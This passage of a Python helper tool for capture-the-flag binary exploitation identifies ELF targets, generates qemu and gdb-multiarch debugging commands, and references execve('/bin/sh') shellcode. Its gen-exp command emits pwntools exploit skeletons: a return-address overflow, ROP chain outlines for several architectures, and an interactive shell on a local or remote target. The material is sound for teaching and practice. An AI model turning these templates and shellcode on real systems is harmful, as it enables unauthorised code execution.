        out.append("e_flags 带 EF_MIPS_ABI2：n32 ABI，指针 32 位但寄存器 64 位，-L 要用 n32 库根"
                   "（/usr/mips64el-linux-gnuabin32），否则 ld.so 对不上。")
    if elf.e_machine == EM_RISCV and (elf.e_flags & 1):
        out.append("RV64GC（EF_RISCV_RVC=1）：存在 2 字节压缩指令，gadget 可能不在 4 字节边界；"
                   "ROPgadget 要开 --multibr 才找得到。")
    if elf.e_machine == EM_AARCH64:
        out.append("AArch64：返回地址在 x30(lr)，没有 pop;ret；gadget 形态多是 "
                   "ldp x19,x20,[sp],#0x10; ...; ret。sp 必须 16 字节对齐，否则 stp/ldp 触发 alignment fault。")
    return out


def identify(path: str):
    return identify_bytes(load_binary(path), path)


# ------------------------------------------------------------- qemu-cmd

def qemu_cmd(elf_path, port, lib, strace, gdb_script, out, bps, argv, log_level):
    info = identify(elf_path)
    rt = info["runtime"]
    qemu = rt["qemu"]
    libroot = lib if lib else rt["libroot"]
    # 静态目标不需要 -L；只有用户显式 --lib 时才写进命令，
    # 免得读者把"交叉 sysroot"当成跨架构联调的必要条件。
    use_lib = bool(libroot) and (not info["static"] or bool(lib))
    if port is None:
        port = 1234
    if port < 1 or port > 65535:
        raise HelperError("--port 必须在 1-65535，收到: %r" % port)
    extra = list(argv or [])
    binpath = elf_path

    def _q(cmd_list):
        return " ".join(_sh(p) for p in cmd_list)

    base = [qemu]
    if use_lib:
        base += ["-L", libroot]
    base += ["-g", str(port)]
    base += extra
    base += [binpath]
    run_cmd = _q(base)

    run_nogdb = [qemu] + (["-L", libroot] if use_lib else []) + extra + [binpath]
    plain_cmd = _q(run_nogdb)

    env_cmd = None
    if use_lib:
        env_cmd = "QEMU_LD_PREFIX=%s %s" % (_sh(libroot), _q([qemu, "-g", str(port)] + extra + [binpath]))
    else:
        env_cmd = "# 静态链接目标：无需 QEMU_LD_PREFIX；动态目标必须先指定库根"

    strace_cmd = _q([qemu, "-strace"] + (["-L", libroot] if use_lib else [])
                    + ["-g", str(port)] + extra + [binpath])

    # gdb-multiarch 侧：-ex 串一行给，.gdb 脚本给文件
    arch = rt["gdb_multiarch"]
    endian = rt["gdb_endian"]
    gdb_ex = [ "gdb-multiarch", "-q", elf_path,
               "-ex", "set architecture %s" % arch ]
    if info["endian"] == "big":
        gdb_ex += ["-ex", "set endian big"]
    gdb_ex += ["-ex", "set sysroot %s" % (libroot or "."),
               "-ex", "target remote :%d" % port]
    for b in (bps or []):
        gdb_ex += ["-ex", "b *%s" % b]
    gdb_ex += ["-ex", "c"]
    gdb_cmd = _q(gdb_ex)

    reg_ret = "$ra" if info["machine"] in ("MIPS", "RISC-V") else (
        "$lr" if info["machine"] in ("ARM", "AArch64") else "$rsp")

    script_lines = [
        "# pwn-cross-arch-mips-arm :: gdb-multiarch 联调脚本（%s / %s / %s）"
        % (info["machine"], info["elf_class"], info["endian"]),
        "# 生成来源: helper.py qemu-cmd --elf %s --port %d" % (elf_path, port),
        "set pagination off",
        "set confirm off",
        "set print pretty on",
        "file %s" % elf_path,
        "set architecture %s" % arch,
    ]
    if info["endian"] == "big":
        script_lines += ["# 大端：gdb 必须显式切，否则反汇编整段错位",
                         "set endian big"]
    script_lines += [
        "set sysroot %s" % (libroot or "."),
        "# qemu-user 不做 ASLR：ET_EXEC 直接填静态 vaddr，PIE 先 attach 再 info proc mappings 取基址",
        "target remote :%d" % port,
    ]
    for b in (bps or []):
        script_lines.append("b *%s" % b)
    script_lines += [
        "# 断点必须用 `b *0x...`：qemu-user 侧没有可供 gdb 解析的符号上下文，"
        "`b main` 在 remote 模式下常常 settle 到错误地址",
        "x/20i $pc",
        "info registers",
        "p/x %s" % reg_ret,
        "p/x $sp",
    ]
    for r in (["$x0", "$x1", "$x2", "$x8", "$x30"] if info["machine"] == "AArch64" else
              ["$r0", "$r1", "$r2", "$r7"] if info["machine"] == "ARM" else
              ["$a0", "$a1", "$a2", "$v0"] if info["machine"] == "MIPS" else
              ["$a0", "$a1", "$a2", "$a7"] if info["machine"] == "RISC-V" else
              ["$rdi", "$rsi", "$rdx", "$rax"]):
        script_lines.append("p/x %s" % r)
    script = "\n".join(script_lines) + "\n"

    res = {
        "file": elf_path,
        "machine": info["machine"],
        "endian": info["endian"],
        "arch_profile": {"qemu": qemu, "gdb_arch": arch, "libroot": libroot,
                         "syscall_insn": rt["syscall_insn"]},
        "port": port,
        "libroot": libroot,
        "commands": {
            "qemu_with_gdbstub": run_cmd,
            "qemu_plain": plain_cmd,
            "qemu_env_prefix": env_cmd,
            "qemu_strace": strace_cmd if strace else None,
            "gdb_multiarch": gdb_cmd,
        },
        "gdb_script": script,
        "default_out": "gdb-multiarch.gdb",
        "written": None,
        "tips": [],
    }
    res["tips"].append("先起 qemu（它会阻塞在 -g 上等 gdb），再跑 gdb-multiarch；反过来会 connect refused。")
    if not use_lib and info["static"]:
        res["tips"].append("目标是静态链接（无 PT_INTERP）：命令里刻意不带 -L；"
                           "静态题没有 libc 可泄露，exp 只能走 syscall/ROP 直出。")
    elif not use_lib:
        res["tips"].append("x86 系目标在 x86 宿主上无需交叉库根，命令里不带 -L。")
    elif not os.path.isdir(localize_path(libroot)):
        res["tips"].append("库根 %s 在本机不存在：Windows 侧看不到 WSL 路径属正常；"
                           "真跑前确认 apt install gcc-aarch64-linux-gnu / libc6-arm64-cross 之类装过。"
                           % libroot)
    if log_level:
        res["tips"].append("-strace 打出的 syscall 序列是「到底跑没跑到漏洞点」的第一手证据："
                           "read(0,buf,0x200) 出现在哪一行，offset 就已经被现实验证过一次。")
    if out:
        with open(out, "w", encoding="utf-8", newline="\n") as fh:
            fh.write(script)
        res["written"] = out
    return res


def _sh(s: str) -> str:
    s = str(s)
    if re.search(r"[\s\"'|&;<>()$]", s):
        return '"%s"' % s.replace('"', '\\"')
    return s


# ------------------------------------------------------------------ regmap

def regmap(arch):
    key = REG_ALIASES.get((arch or "").lower(), (arch or "").lower())
    if key not in REGMAP:
        raise HelperError("--arch 只支持 %s，收到: %s"
                          % ("/".join(sorted(REGMAP)), arch))
    row = dict(REGMAP[key])
    sc = SHELLCODE.get(key, {})
    row["key"] = key
    row["shellcode"] = {
        "name": sc.get("name", ""),
        "abi_note": sc.get("abi_note", ""),
        "asm": sc.get("asm", []),
        "hex": sc.get("hex", ""),
        "size": sc.get("size", 0),
        "byte_level": bool(sc.get("hex")),
        "pitfall": sc.get("pitfall", ""),
    }
    row["all_arches"] = {k: {"syscall_nr": v["syscall_nr"], "args": v["args"],
                             "ret": v["ret"], "ret_addr": v["ret_addr"],
                             "insn": v["insn"], "execve_nr": v["execve_nr"],
                             "delay_slot": v["delay_slot"]} for k, v in REGMAP.items()}
    return row


# ------------------------------------------------------------------ gen-exp

EXP_HEAD = '''#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# pwntools exp 骨架，由 pwn-cross-arch-mips-arm/helper.py gen-exp 生成
# arch=@T_ARCH@  bits=@T_BITS@  endian=@T_ENDIAN@  offset=@T_OFF@
# 用法:  python3 exp.py LOCAL          (qemu-user 直跑)
#        python3 exp.py GDB            (qemu -g + gdb-multiarch 联调)
#        python3 exp.py REMOTE HOST PORT
from pwn import *

context.log_level = "info"
context.arch = "@T_PWN@"
context.bits = @T_BITS@
context.endian = "@T_ENDIAN@"

BIN  = "@T_BIN@"
LIB  = "@T_LIB@"
PORT = @T_PORT@
OFF  = @T_OFF@            # 覆盖到"返回地址"的实测偏移（cyclic/gdb 得出，不是帧大小）
QEMU = "@T_QEMU@"

elf = ELF(BIN, checksec=False)

def start():
    if args.REMOTE:
        return remote(args.HOST or "127.0.0.1", int(args.PORT or 9999))
    if args.GDB:
        # -g 会让 qemu 阻塞等 gdb 连上，所以必须先起进程再 attach
        io = process([QEMU, "-g", str(PORT), "-L", LIB, BIN])
        log.info("%s -q %s -ex 'set architecture @T_GDBARCH@' -ex 'target remote :%d'" % (GDB_BIN, BIN, PORT))
        return io
    return process([QEMU, "-L", LIB, BIN])

GDB_BIN = "gdb-multiarch"
'''

EXP_TAIL = '''
io = start()

# ------------------------------------------------------------------ ① 泄露/交互
io.recvuntil(b"> ")
payload = b"A" * OFF
@T_LEAK@

@T_ROP@

io.send(payload)
io.interactive()
'''

LEAK_BLOCK = {
    "x86_64": "payload += p64(elf.plt.get(\"puts\", 0) or 0x401030)   # 崩点/泄露点：换成真实 gadget",
    "i386": "payload += p32(elf.plt.get(\"puts\", 0) or 0x8049030)   # 32 位参数走栈，栈上要再排 4 字节返回",
    "aarch64": "payload += p64(elf.sym.get(\"main\", 0) or 0x400800)  # x30 覆盖：ret 直接蹦到这里",
    "arm": "payload += p32((elf.sym.get(\"main\", 0) or 0x10400) | 1)  # 末位=1 才会切到 Thumb",
    "mips": "payload += p32(elf.sym.get(\"main\", 0) or 0x400800)      # $ra 覆盖；后面还有 8 字节 delay slot 区",
    "riscv64": "payload += p64(elf.sym.get(\"main\", 0) or 0x10400)   # ra(x1) 覆盖",
}

ROP_BLOCK = {
    "x86_64": '''# --- x86-64 ROP 骨架 ---------------------------------------------------
# 栈对齐：进入 system 前 rsp 必须 16 字节对齐，差 8 就在链首补一个 `ret`。
# rop = ROP(elf)
# pop_rdi = rop.find_gadget(["pop rdi", "ret"]).address
# ret     = rop.find_gadget(["ret"]).address
# payload += p64(pop_rdi) + p64(binsh) + p64(ret) + p64(system)
''',
    "i386": '''# --- i386 ROP 骨架 ----------------------------------------------------
# 参数全在栈上：call 之前栈长得像 [func][ret][arg1][arg2]，没有寄存器 gadget 依赖。
# payload += p32(elf.plt["system"]) + p32(0xdeadbeef) + p32(binsh)
''',
    "aarch64": '''# --- AArch64 ROP 骨架 -------------------------------------------------
# x30 是返回地址：ret 等于 `br x30`，每次跳转前 x30 必须是下一跳地址。
# AArch64 没有 pop;ret；常见 gadget 是函数尾部的
#     ldp x19, x20, [sp], #0x10 ; ... ; ret      <- 一次吃 16 字节、控两个 callee-saved
#     ldp x29, x30, [sp], #0x10 ; ret            <- 只控 x30，最干净的"控 PC"形态
#     mov x0, x19 ; blr x20                      <- 传参 gadget：x0 从 x19 来
# 关键约束：sp 必须 16 字节对齐。缺 8 字节时 stp x29,x30,[sp,#-0x10]! 会触发
# alignment fault（SIGBUS，不是 SIGSEGV），现象是"payload 明明对，一进去就炸"。
# payload += p64(LDP_X29_X30) + p64(0) + p64(next_gadget)
''',
    "arm": '''# --- ARM32 ROP 骨架 ---------------------------------------------------
# r0-r3 传参；函数 epilogue 常见 `pop {r4, pc}`，pc 也能被 pop 直接控。
# Thumb 位：bx/blx 的目标地址最低位 = 1 表示"按 Thumb 解释"，所以 Thumb gadget 要 |1；
#           反过来 ARM 指令的地址末位必须是 0，搞错就是 SIGILL 立刻炸在跳转点。
# 栈对齐 8 字节（AAPCS）。
# payload += p32(pop_r0_pc) + p32(binsh) + p32(system_thumb | 1)
''',
    "mips": '''# --- MIPS ROP 骨架 ---------------------------------------------------
# $ra($31) 存返回地址，但 `jr $ra` / `jalr $t9` 后面那条 **delay slot 会先执行**：
# 所以每一"格"是 8 字节 —— [gadget 指令][delay slot 指令]，链子要按 8 字节排。
# 覆盖到 $ra 的偏移通常比栈帧大 0x4~0x8（$sp 之外还有 ra/s0 的保存区），必须实测。
# PIC/$gp：-fPIC 编译的叶子函数会先 `lw $t9, %call16(f)($gp)` 再 `jalr $t9`，
#           $gp 不对就跳到垃圾；打这类函数要么先恢复 $gp，要么改找非 PIC 的 gadget。
# I-Cache：MIPS 的 D-Cache 和 I-Cache 不同步。往栈/堆写 shellcode 后直接跳会执行到旧指令，
#          必须先 cacheflush(addr,len) 或 mprotect(PROT_EXEC) 后再跳。
# payload += p32(gadget) + p32(delay_slot_nop)
''',
    "riscv64": '''# --- RISC-V ROP 骨架 --------------------------------------------------
# ra(x1) 是返回地址，a0-a5 传参，ecall 进内核（号走 a7）。
# RV64GC 开着 C 扩展：存在 2 字节压缩指令，gadget 可能落在 2 字节边界，
#   ROPgadget 要加 --multibr 才找得到；手工搜 gadget 按 2 字节步进扫。
# 栈对齐 16 字节。
# payload += p64(pop_a0_ra) + p64(binsh) + p64(system)
''',
}


def gen_exp(arch, offset, lib, bin_path, port, out):
    key = REG_ALIASES.get((arch or "").lower(), (arch or "").lower())
    if key not in REGMAP:
        raise HelperError("--arch 只支持 %s，收到: %s" % ("/".join(sorted(REGMAP)), arch))
    if offset is None:
        raise HelperError("必须给 --offset（覆盖到返回地址的实测偏移）")
    if offset < 1:
        raise HelperError("--offset 必须 ≥ 1，收到: %d" % offset)
    if port is None:
        port = 1234
    row = REGMAP[key]
    prof = profile(REGMAP_TO_EM[key], row["bits"], row["endian"])
    if lib is None:
        lib = prof["libroot"]
    qemu = prof["qemu"]
    gdbarch = prof["gdb"]

    head = (EXP_HEAD.replace("@T_ARCH@", row["arch"]).replace("@T_BITS@", str(row["bits"]))
            .replace("@T_ENDIAN@", row["endian"]).replace("@T_OFF@", "0x%x" % offset)
            .replace("@T_PWN@", row["pwntools"]).replace("@T_BIN@", bin_path or "./bin")
            .replace("@T_LIB@", lib or "").replace("@T_PORT@", str(port))
            .replace("@T_QEMU@", qemu).replace("@T_GDBARCH@", gdbarch))
    tail = (EXP_TAIL.replace("@T_LEAK@", LEAK_BLOCK[key])
            .replace("@T_ROP@", ROP_BLOCK[key])
            .replace("@T_OFF@", "0x%x" % offset))
    code = head + "\n" + tail
    res = {"arch": key, "arch_label": row["arch"], "bits": row["bits"], "endian": row["endian"],
           "pwntools_arch": row["pwntools"], "gdb_multiarch": gdbarch, "qemu": qemu,
           "offset": offset, "lib": lib, "bin": bin_path or "./bin", "port": port,
           "delay_slot": row["delay_slot"], "stack_align": row["align"],
           "default_out": "exp_%s.py" % key, "code": code, "written": None,
           "lines": code.count("\n")}
    if out:
        with open(out, "w", encoding="utf-8", newline="\n") as fh:
            fh.write(code)
        res["written"] = out
    return res


# ---------------------------------------------------------------- 渲染层

def fmt_identify(r):
    rt = r["runtime"]
    out = []
    out.append("file    : %s  (%d bytes, sha256 %s)" % (r["file"], r["size"], r["sha256"][:16]))
    out.append("elf     : %s  %s  %s  type=%s(%s)%s"
               % (r["elf_class"], r["machine"], r["endian"], r["type"], r["kind"],
                  "  PIE" if r["pie"] else ""))
    out.append("abi     : syscall=%s  float=%s%s"
               % (r["abi"]["syscall_abi"], r["abi"]["float"],
                  ("  " + r["abi"]["extra"]) if r["abi"]["extra"] else ""))
    out.append("entry   : %s   osabi=%s   static=%s" % (r["entry"], r["osabi"], r["static"]))
    out.append("interp  : %s" % (r["interp"] or "<无 PT_INTERP：静态链接>"))
    if r["needed"]:
        out.append("needed  : %s" % ", ".join(r["needed"]))
    out.append("e_flags : %s" % r["e_flags"]["raw"])
    for e in r["e_flags"]["entries"]:
        out.append("  %-24s %-8s %s" % (e["name"], e["value"], e["note"]))
    out.append("runtime : qemu=%s   -L %s" % (rt["qemu"], rt["libroot"] or "<不需要>"))
    out.append("          gdb-multiarch: set architecture %s%s"
               % (rt["gdb_multiarch"], "  + set endian big" if r["endian"] == "big" else ""))
    out.append("          pwntools context.arch=%s  syscall=%s"
               % (rt["pwntools_arch"], rt["syscall_insn"]))
    if rt["libroot"] and not rt["libroot_exists"]:
        out.append("          [注意] 库根在本机不存在（Windows 侧看不到 WSL 路径属正常）")
    if r["notes"]:
        out.append("notes   :")
        for n in r["notes"]:
            out.append("  - %s" % n)
    return "\n".join(out)


def fmt_qemu(r):
    c = r["commands"]
    out = []
    out.append("[环境] %s  %s  qemu=%s  gdb=set architecture %s"
               % (r["machine"], r["endian"], r["arch_profile"]["qemu"], r["arch_profile"]["gdb_arch"]))
    out.append("")
    out.append("# 1) 起 qemu（阻塞等 gdb）")
    out.append(c["qemu_with_gdbstub"])
    out.append("")
    out.append("# 2) 另开一个终端 attach")
    out.append(c["gdb_multiarch"])
    out.append("")
    out.append("# 3) 两个等价变体")
    out.append(c["qemu_env_prefix"])
    out.append(c["qemu_strace"] if c["qemu_strace"] else
               "# （--strace 未开；加 --strace 可看 syscall 序列）")
    out.append("")
    out.append("# 4) 不调试、纯跑")
    out.append(c["qemu_plain"])
    if r["written"]:
        out.append("")
        out.append("[ok] gdb 脚本 → %s" % r["written"])
    for t in r["tips"]:
        out.append("  * %s" % t)
    return "\n".join(out)


def fmt_regmap(r):
    out = []
    out.append("[%s] bits=%d  endian=%s  栈对齐=%d  delay_slot=%s"
               % (r["arch"], r["bits"], r["endian"], r["align"], r["delay_slot"]))
    out.append("  syscall 号 : %s" % r["syscall_nr"])
    out.append("  传参寄存器 : %s" % ", ".join(r["args"]))
    out.append("  返回寄存器 : %s" % r["ret"])
    out.append("  返回地址   : %s   (gdb: %s)" % (r["ret_addr"], r["ret_addr_alias"]))
    out.append("  PC/指令    : %s / %s" % (r["pc"], r["insn"]))
    out.append("  execve 号  : %s" % r["execve_nr"])
    sc = r["shellcode"]
    out.append("")
    out.append("shellcode %s  (%d bytes, byte-level=%s)" % (sc["name"], sc["size"], sc["byte_level"]))
    for line in sc["asm"]:
        out.append("  %s" % line)
    if sc["hex"]:
        out.append("  hex : %s" % sc["hex"])
    out.append("  abi : %s" % sc["abi_note"])
    out.append("  坑  : %s" % sc["pitfall"])
    out.append("")
    out.append("全部架构对照：")
    out.append("  %-9s %-12s %-28s %-10s %-14s %-8s" %
               ("arch", "sys_nr", "args", "ret", "ret_addr", "execve"))
    for k, v in r["all_arches"].items():
        out.append("  %-9s %-12s %-28s %-10s %-14s %-8s"
                   % (k, v["syscall_nr"], ",".join(v["args"]), v["ret"],
                      v["ret_addr"], v["execve_nr"]))
    return "\n".join(out)


def fmt_gen_exp(r):
    head = ("[ok] %s  exp 骨架  offset=%d  arch=%s(%d) endian=%s qemu=%s gdb=%s  栈对齐=%d delay_slot=%s"
            % ("→ " + r["written"] if r["written"] else "(未落盘)", r["offset"], r["arch_label"],
               r["bits"], r["endian"], r["qemu"], r["gdb_multiarch"], r["stack_align"], r["delay_slot"]))
    if r["written"]:
        return head
    return head + "\n" + r["code"]


# ---------------------------------------------------------------- selftest

def _mk_elf(ei_class, ei_data, machine, e_type, flags, bits, interp=None, entry=0x400000):
    """构造最小合法 ELF（头 + 1 个 PT_LOAD [+ PT_INTERP]），只为驱动解析器。"""
    endian = "<" if ei_data == 1 else ">"
    ehsize = 64 if bits == 64 else 52
    phentsize = 56 if bits == 64 else 32
    phnum = 2 if interp else 1
    blob = bytearray(ehsize + phentsize * phnum + 0x40)
    blob[0:4] = b"\x7fELF"
    blob[4] = 2 if bits == 64 else 1
    blob[5] = ei_data
    blob[6] = 1
    blob[7] = 0
    struct.pack_into(endian + "H", blob, 0x10, e_type)
    struct.pack_into(endian + "H", blob, 0x12, machine)
    struct.pack_into(endian + "I", blob, 0x14, 1)
    phoff = ehsize
    if bits == 64:
        struct.pack_into(endian + "Q", blob, 0x18, entry)
        struct.pack_into(endian + "Q", blob, 0x20, phoff)
        struct.pack_into(endian + "I", blob, 0x30, flags)
        struct.pack_into(endian + "H", blob, 0x34, ehsize)
        struct.pack_into(endian + "H", blob, 0x36, phentsize)
        struct.pack_into(endian + "H", blob, 0x38, phnum)
    else:
        struct.pack_into(endian + "I", blob, 0x18, entry)
        struct.pack_into(endian + "I", blob, 0x1C, phoff)
        struct.pack_into(endian + "I", blob, 0x24, flags)
        struct.pack_into(endian + "H", blob, 0x28, ehsize)
        struct.pack_into(endian + "H", blob, 0x2A, phentsize)
        struct.pack_into(endian + "H", blob, 0x2C, phnum)
    # PT_LOAD
    lo = phoff
    if bits == 64:
        struct.pack_into(endian + "I", blob, lo, 1)
        struct.pack_into(endian + "I", blob, lo + 4, 5)
        struct.pack_into(endian + "Q", blob, lo + 8, 0)
        struct.pack_into(endian + "Q", blob, lo + 0x10, 0x400000)
        struct.pack_into(endian + "Q", blob, lo + 0x20, len(blob))
        struct.pack_into(endian + "Q", blob, lo + 0x28, len(blob))
    else:
        struct.pack_into(endian + "I", blob, lo, 1)
        struct.pack_into(endian + "I", blob, lo + 4, 0)
        struct.pack_into(endian + "I", blob, lo + 8, 0x400000)
        struct.pack_into(endian + "I", blob, lo + 0x10, len(blob))
        struct.pack_into(endian + "I", blob, lo + 0x14, len(blob))
        struct.pack_into(endian + "I", blob, lo + 0x18, 5)
    if interp:
        iname = interp.encode() + b"\x00"
        str_off = ehsize + phentsize * phnum
        blob[str_off:str_off + len(iname)] = iname
        io = phoff + phentsize
        if bits == 64:
            struct.pack_into(endian + "I", blob, io, 3)
            struct.pack_into(endian + "Q", blob, io + 8, str_off)
            struct.pack_into(endian + "Q", blob, io + 0x10, 0x400000 + str_off)
            struct.pack_into(endian + "Q", blob, io + 0x20, len(iname))
            struct.pack_into(endian + "Q", blob, io + 0x28, len(iname))
        else:
            struct.pack_into(endian + "I", blob, io, 3)
            struct.pack_into(endian + "I", blob, io + 4, str_off)
            struct.pack_into(endian + "I", blob, io + 8, 0x400000 + str_off)
            struct.pack_into(endian + "I", blob, io + 0x10, len(iname))
            struct.pack_into(endian + "I", blob, io + 0x14, len(iname))
    return bytes(blob)


def run_selftest():
    checks = []

    def ck(name, cond, detail=""):
        checks.append({"check": name, "ok": bool(cond), "detail": detail})

    # 1) e_machine 表必须覆盖任务书点名的 6 个 id
    need = {62: "x86-64", 3: "i386", 40: "ARM", 183: "AArch64", 8: "MIPS", 243: "RISC-V"}
    ck("machine_table", all(MACHINE_NAME.get(k) == v for k, v in need.items()),
       ",".join(str(k) for k in need))

    # 2) AArch64 LE 动态 PIE
    blob = _mk_elf(2, 1, EM_AARCH64, 3, 0, 64, interp="/lib/ld-linux-aarch64.so.1")
    r = identify_bytes(blob, "<aarch64>")
    ck("aarch64_class", r["elf_class"] == "ELF64" and r["machine"] == "AArch64", r["elf_class"])
    ck("aarch64_qemu", r["runtime"]["qemu"] == "qemu-aarch64", r["runtime"]["qemu"])
    ck("aarch64_gdb", r["runtime"]["gdb_multiarch"] == "aarch64", r["runtime"]["gdb_multiarch"])
    ck("aarch64_kind", r["kind"] == "pie" and r["pie"] is True, r["kind"])
    ck("aarch64_libroot", r["runtime"]["libroot"] == "/usr/aarch64-linux-gnu",
       r["runtime"]["libroot"])

    # 3) ARM32 LE, EABI5 + hard float
    blob = _mk_elf(1, 1, EM_ARM, 2, 0x05000400, 32, interp="/lib/ld-linux-armhf.so.3", entry=0x10401)
    r = identify_bytes(blob, "<arm>")
    eabi = [e for e in r["e_flags"]["entries"] if e["name"] == "EF_ARM_EABI_VER"]
    fa = [e for e in r["e_flags"]["entries"] if e["name"] == "EF_ARM_ABI_FLOAT"]
    ck("arm_eabi5", eabi and eabi[0]["value"] == "0x5", eabi[0]["value"] if eabi else "missing")
    ck("arm_hardfloat", fa and "hard-float" in fa[0]["note"], fa[0]["note"] if fa else "missing")
    ck("arm_qemu", r["runtime"]["qemu"] == "qemu-arm", r["runtime"]["qemu"])
    ck("arm_libroot", r["runtime"]["libroot"] == "/usr/arm-linux-gnueabihf",
       r["runtime"]["libroot"])
    ck("arm_thumb_note", any("Thumb" in n for n in r["notes"]),
       "entry=0x10401 低位=1")

    # 4) MIPS32 大端（老路由器镜像的典型形态）
    blob = _mk_elf(1, 2, EM_MIPS, 2, 0x60001001, 32, entry=0x00400500)
    r = identify_bytes(blob, "<mips>")
    ck("mips_bigendian", r["endian"] == "big", r["endian"])
    ck("mips_qemu", r["runtime"]["qemu"] == "qemu-mips", r["runtime"]["qemu"])
    ck("mips_gdb", r["runtime"]["gdb_multiarch"] == "mips", r["runtime"]["gdb_multiarch"])
    ck("mips_abi_o32", r["abi"]["syscall_abi"] == "o32", str(r["abi"]["syscall_abi"]))
    ck("mips_static", r["static"] is True and r["kind"] == "static-exec", r["kind"])
    ck("mips_bigendian_note", any("endian='big'" in n for n in r["notes"]), "大端 payload 打包提示")

    # 5) RISC-V 64 with RVC
    blob = _mk_elf(2, 1, EM_RISCV, 2, 0x0005, 64, entry=0x10400)
    r = identify_bytes(blob, "<riscv>")
    ck("riscv_qemu", r["runtime"]["qemu"] == "qemu-riscv64", r["runtime"]["qemu"])
    ck("riscv_gdb", r["runtime"]["gdb_multiarch"] == "riscv:rv64", r["runtime"]["gdb_multiarch"])
    ck("riscv_rvc_note", any("2 字节" in n for n in r["notes"]), "RVC 提示")

    # 6) 寄存器映射完整性：谁少了返回地址寄存器，整条链子就搭不起来
    ok_reg = True
    for k in ("x86_64", "i386", "aarch64", "arm", "mips", "riscv64"):
        row = REGMAP.get(k)
        if not row or not row["syscall_nr"] or not row["args"] or not row["ret"] or not row["ret_addr"]:
            ok_reg = False
    ck("regmap_complete", ok_reg, "6 架构 × (sys_nr/args/ret/ret_addr)")
    ck("regmap_aarch64_lr", REGMAP["aarch64"]["ret_addr"].startswith("x30"), REGMAP["aarch64"]["ret_addr"])
    ck("regmap_mips_delay", REGMAP["mips"]["delay_slot"] is True, "MIPS delay slot")
    ck("regmap_arm_align", REGMAP["arm"]["align"] == 8, "AAPCS 8 字节")

    # 7) shellcode 字节自洽：长度与时序对齐，末条指令必须是 svc/syscall 编码
    a64 = SHELLCODE["aarch64"]["hex"]
    ck("sc_aarch64_len", len(bytes.fromhex(a64)) == SHELLCODE["aarch64"]["size"] == 40,
       "%d bytes" % len(bytes.fromhex(a64)))
    ck("sc_aarch64_svc", bytes.fromhex(a64)[-4:] == bytes.fromhex("010000d4"),
       bytes.fromhex(a64)[-4:].hex())
    armhex = SHELLCODE["arm"]["hex"]
    ck("sc_arm_len", len(bytes.fromhex(armhex)) == SHELLCODE["arm"]["size"] == 28,
       "%d bytes" % len(bytes.fromhex(armhex)))
    ck("sc_arm_svc", bytes.fromhex(armhex)[16:20] == bytes.fromhex("000000ef"),
       bytes.fromhex(armhex)[16:20].hex())
    ck("sc_arm_endswith_str", bytes.fromhex(armhex)[20:] == b"/bin/sh\x00",
       bytes.fromhex(armhex)[20:].decode("latin-1"))

    # 8) regmap 子命令对四个架构都出得来人读串
    ok_map = True
    for a in ("aarch64", "arm", "mips", "riscv64", "x86_64", "i386"):
        row = regmap(a)
        ok_map = ok_map and row["shellcode"]["name"] != "" and len(row["all_arches"]) == 6
    ck("regmap_render", ok_map, "6 架构均输出 shellcode 名与对照表")

    # 9) gen-exp：模板替换不能漏词，架构口径必须落进代码
    exp = gen_exp("aarch64", 0x88, "/usr/aarch64-linux-gnu", "./bin", 1234, None)
    code = exp["code"]
    ck("genexp_arch", 'context.arch = "aarch64"' in code, "context.arch")
    ck("genexp_offset", "OFF  = 0x88" in code, "offset 落盘")
    ck("genexp_qemu", "qemu-aarch64" in code and "-L" in code, "qemu process 骨架")
    ck("genexp_no_placeholder", "@T_" not in code, "无未替换占位符")
    ck("genexp_x30_note", "x30" in code and "16 字节对齐" in code, "x30/对齐说明")
    expm = gen_exp("mips", 0x28, "/usr/mips-linux-gnu", "./bin", 1234, None)
    ck("genexp_mips_delay", "delay slot" in expm["code"] and expm["delay_slot"] is True,
       "MIPS delay slot 说明")
    ck("genexp_endian_field", 'context.endian = "little"' in expm["code"], "endian 落盘")

    # 10) qemu-cmd：命令里必须同时有 -g 与 target remote，且库根可覆盖
    blob = _mk_elf(2, 1, EM_AARCH64, 3, 0, 64, interp="/lib/ld-linux-aarch64.so.1")
    tmp = os.path.join(os.environ.get("TEMP", "."), "_crossarch_selftest.elf")
    wrote = False
    try:
        with open(tmp, "wb") as fh:
            fh.write(blob)
        wrote = True
        q = qemu_cmd(tmp, 4444, "/opt/sysroot-a64", True, True, None, ["0x400800"], [], None)
        ck("qemucmd_stub", "-g 4444" in q["commands"]["qemu_with_gdbstub"], q["commands"]["qemu_with_gdbstub"][:48])
        ck("qemucmd_lib", "-L /opt/sysroot-a64" in q["commands"]["qemu_with_gdbstub"], "库根覆盖生效")
        ck("qemucmd_env", "QEMU_LD_PREFIX=/opt/sysroot-a64" in q["commands"]["qemu_env_prefix"], "环境变量写法")
        ck("qemucmd_strace", "-strace" in (q["commands"]["qemu_strace"] or ""), "strace 变体")
        ck("qemucmd_gdb_attach", "target remote :4444" in q["commands"]["gdb_multiarch"], "attach 命令")
        ck("qemucmd_script_bp", "b *0x400800" in q["gdb_script"], "断点绝对地址")
        ck("qemucmd_script_regs", "p/x $x30" in q["gdb_script"] and "info registers" in q["gdb_script"],
           "寄存器快照")
    finally:
        if wrote:
            try:
                os.remove(tmp)
            except OSError:
                pass

    # 11) 错误路径必须抛 HelperError（CLI 层转 rc=2，不许 traceback）
    try:
        identify_bytes(b"MZ\x90\x00" + b"\x00" * 60, "<pe>")
        ck("bad_magic", False, "非 ELF 未报错")
    except HelperError:
        ck("bad_magic", True, "HelperError → rc=2")
    try:
        profile(9999, 64, "little")
        ck("bad_machine", False, "未知 e_machine 未报错")
    except HelperError:
        ck("bad_machine", True, "HelperError → rc=3 语义")
    try:
        regmap("sparc")
        ck("bad_arch", False, "未知 arch 未报错")
    except HelperError:
        ck("bad_arch", True, "HelperError")

    # 12) 静态目标不该被塞 -L：交叉 sysroot 只有动态链接才必要
    blob = _mk_elf(2, 1, EM_AARCH64, 2, 0, 64, entry=0x4000b0)
    wrote = False
    try:
        with open(tmp, "wb") as fh:
            fh.write(blob)
        wrote = True
        qs = qemu_cmd(tmp, None, None, False, False, None, None, None, False)
        ck("qemucmd_static_no_L", " -L " not in qs["commands"]["qemu_with_gdbstub"],
           qs["commands"]["qemu_with_gdbstub"])
        ck("qemucmd_default_port", "-g 1234" in qs["commands"]["qemu_with_gdbstub"], "默认端口 1234")
    finally:
        if wrote:
            try:
                os.remove(tmp)
            except OSError:
                pass

    failed = sum(1 for c in checks if not c["ok"])
    return {"checks": len(checks), "failed": failed, "items": checks}


# ---------------------------------------------------------------- CLI

def emit_json(obj):
    print(json.dumps(obj, ensure_ascii=False, indent=2))


